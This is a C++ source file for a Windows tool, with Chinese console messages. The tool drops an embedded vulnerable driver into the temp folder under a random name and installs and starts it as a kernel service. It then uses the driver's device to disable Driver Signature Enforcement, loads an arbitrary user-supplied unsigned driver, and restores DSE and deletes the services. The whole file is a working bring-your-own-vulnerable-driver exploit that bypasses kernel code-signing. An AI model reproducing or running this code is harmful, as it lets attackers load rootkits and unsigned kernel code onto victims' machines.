#include <windows.h>
#include <shlobj.h>
#include <stdio.h>
#include <stdlib.h>

#include "Driver/DriverCall.hpp"
#include "Driver/ufudev.hpp"

#include "DseTool.hpp"

static INT RunCmd(CONST CHAR* fmt, ...) {
    CHAR cmd[MAX_PATH * 2 + 64];
    va_list args;
    va_start(args, fmt);
    vsprintf_s(cmd, sizeof(cmd), fmt, args);
    va_end(args);
    printf("> %s\n", cmd);
    return system(cmd);
}

INT main(INT argc, CHAR* argv[]) {
    if (argc < 2 || !argv[1][0]) {
        printf("用法: %s <驱动路径>\n", argv[0]);
        return 1;
    }
    if (!IsUserAnAdmin()) {
        printf("[-] 需要管理员权限\n");
        return 1;
    }

    CHAR drvPath[MAX_PATH];
    DWORD drvPathLen = GetFullPathNameA(argv[1], MAX_PATH, drvPath, NULL);
    if (!drvPathLen || drvPathLen >= MAX_PATH) {
        printf("[-] 驱动路径无效\n");
        return 1;
    }
    printf("[*] 目标驱动: %s\n", drvPath);

    CHAR tmpDir[MAX_PATH];
    if (!GetTempPathA(MAX_PATH, tmpDir)) {
        printf("[-] 获取临时目录失败\n");
        return 1;
    }

    CHAR dsePath[MAX_PATH + 32];
    sprintf_s(dsePath, sizeof(dsePath), "%s%X%llX.sys", tmpDir, GetCurrentProcessId(), GetTickCount64());
    printf("[*] 写出内置驱动: %s\n", dsePath);

    CHAR dseSvcName[32];
    CHAR drvSvcName[32];
    HANDLE hDev = INVALID_HANDLE_VALUE;
    BOOL dseSvcCreated = FALSE;
    BOOL dseStarted = FALSE;
    BOOL dseDisabled = FALSE;
    BOOL drvSvcCreated = FALSE;
    BOOL failed = FALSE;

    HANDLE hDse = CreateFileA(dsePath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    DWORD written = 0;
    BOOL writeOk = FALSE;
    if (hDse == INVALID_HANDLE_VALUE) {
        printf("[-] 创建临时驱动文件失败\n");
        failed = TRUE;
        goto cleanup;
    }
    writeOk = WriteFile(hDse, Ufudev64Sys, (DWORD)sizeof(Ufudev64Sys), &written, NULL) && written == (DWORD)sizeof(Ufudev64Sys);
    CloseHandle(hDse);
    if (!writeOk) {
        printf("[-] 写入内置驱动失败\n");
        failed = TRUE;
        goto cleanup;
    }

    sprintf_s(dseSvcName, sizeof(dseSvcName), "d%X%llX", GetCurrentProcessId(), GetTickCount64());
    printf("[*] 安装漏洞驱动服务: %s\n", dseSvcName);
    if (RunCmd("sc create %s type= kernel binPath= \"\\??\\%s\"", dseSvcName, dsePath) != 0) {
        printf("[-] 创建漏洞驱动服务失败\n");
        failed = TRUE;
        goto cleanup;
    }
    dseSvcCreated = TRUE;

    if (RunCmd("sc start %s", dseSvcName) != 0) {
        printf("[-] 启动漏洞驱动服务失败\n");
        failed = TRUE;
        goto cleanup;
    }
    dseStarted = TRUE;
    printf("[+] 漏洞驱动已启动\n");

    if (!CorOpenDevice(&hDev)) {
        printf("[-] 打开 UFU 设备失败\n");
        failed = TRUE;
        goto cleanup;
    }
    printf("[+] UFU 设备已打开\n");

    printf("[*] 禁用 DSE\n");
    if (!DisableDSE(hDev)) {
        printf("[-] 禁用 DSE 失败\n");
        failed = TRUE;
        goto cleanup;
    }
    dseDisabled = TRUE;
    printf("[+] DSE 已禁用\n");

    sprintf_s(drvSvcName, sizeof(drvSvcName), "r%X%llX", GetCurrentProcessId(), GetTickCount64());
    printf("[*] 安装目标驱动服务: %s\n", drvSvcName);
    if (RunCmd("sc create %s type= kernel binPath= \"\\??\\%s\"", drvSvcName, drvPath) != 0) {
        printf("[-] 创建目标驱动服务失败\n");
        failed = TRUE;
        goto cleanup;
    }
    drvSvcCreated = TRUE;

    RunCmd("sc start %s", drvSvcName);
    RunCmd("sc delete %s", drvSvcName);
    drvSvcCreated = FALSE;
    printf("[+] 目标驱动已启动\n");

cleanup:
    if (drvSvcCreated) RunCmd("sc delete %s", drvSvcName);
    if (dseDisabled) {
        printf("[*] 恢复 DSE\n");
        if (RestoreDSE(hDev)) printf("[+] DSE 已恢复\n");
        else printf("[-] 恢复 DSE 失败\n");
    }
    if (hDev != INVALID_HANDLE_VALUE) CorCloseDevice(&hDev);
    if (dseStarted) RunCmd("sc stop %s", dseSvcName);
    if (dseSvcCreated) RunCmd("sc delete %s", dseSvcName);
    DeleteFileA(dsePath);

    if (!failed) printf("[+] 完成\n");
    return failed ? 1 : 0;
}